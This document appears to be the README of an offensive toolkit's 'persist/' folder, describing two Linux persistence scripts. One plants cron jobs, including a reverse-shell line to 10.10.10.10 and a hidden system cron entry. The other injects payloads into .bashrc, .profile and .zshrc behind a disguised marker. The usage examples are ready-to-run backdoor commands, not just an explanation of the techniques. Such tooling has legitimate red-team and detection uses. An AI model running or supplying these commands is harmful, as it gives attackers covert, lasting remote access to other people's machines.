# persist/

Persistence mechanisms using native Linux scheduling and shell configuration. No custom binaries, no kernel modules — everything survives a reboot using what's already on the system.

---

## Scripts

### `cron_persist.sh` — Cron-based persistence

**ATT&CK:** T1053.003 — Scheduled Task/Job: Cron

Three modes: `add` a job, `list` all accessible cron entries, `remove` by command match. Supports both user crontab (no privileges needed) and system `/etc/cron.d/` (requires root).

```bash
# Trigger a reverse shell every minute (user crontab)
bash cron_persist.sh add -c "bash -i >& /dev/tcp/10.10.10.10/4444 0>&1"

# Run a beacon every 5 minutes
bash cron_persist.sh add -i "*/5 * * * *" -c "/tmp/beacon.sh 2>/dev/null"

# System-wide persistence (root)
bash cron_persist.sh add -s -n svcmon -i "*/10 * * * *" -c "/opt/.svcmon &"

# Audit all cron entries
bash cron_persist.sh list

# Clean up
bash cron_persist.sh remove -c "/tmp/beacon.sh"
```

**Output:**
```
[+] User cron added for www-data
    */5 * * * * /tmp/beacon.sh 2>/dev/null
```

**Cron expression reference:**

```
* * * * *  command
│ │ │ │ └─ day of week (0-7, 0=Sun)
│ │ │ └─── month (1-12)
│ │ └───── day of month (1-31)
│ └─────── hour (0-23)
└───────── minute (0-59)
```

**How it works:**

User crontab injection uses a subshell pipe to avoid clobbering existing entries:
```bash
(crontab -l 2>/dev/null; echo "$INTERVAL $COMMAND") | crontab -
```

System cron writes to `/etc/cron.d/$name` — crond picks up any file in that directory automatically. `remove` uses `sed -i` with a marker-free grep to find and strip the specific line.

---

### `bashrc_backdoor.sh` — Shell config persistence

**ATT&CK:** T1546.004 — Event Triggered Execution: Unix Shell Configuration Modification

Appends a payload to shell initialization files. The payload executes every time the user opens a new shell session. Uses an internal marker (`# __sys_env_hook__`) to track injected lines, enabling clean removal.

```bash
# Inject into all existing shell configs for current user
bash bashrc_backdoor.sh add -p "nohup /tmp/agent &>/dev/null &"

# Target a specific file
bash bashrc_backdoor.sh add -t /home/alice/.bashrc -p "/tmp/agent &>/dev/null &"

# Check where the marker is present
bash bashrc_backdoor.sh list

# Remove from all targeted files
bash bashrc_backdoor.sh remove
```

**Output:**
```
[+] Injected into /home/user/.bashrc
[+] Injected into /home/user/.bash_profile
```

**Files targeted by default** (if they exist):
- `~/.bashrc` — interactive non-login bash shells
- `~/.bash_profile` — login bash shells
- `~/.profile` — POSIX login shells (also read by dash/sh)
- `~/.zshrc` — interactive zsh shells

**How it works:**

Appends two lines — the marker and the payload — via `printf '\n%s\n%s\n'`. The marker enables idempotent injection (running `add` twice won't duplicate the entry) and clean removal via `sed -i "/$MARKER/,+1d"`.
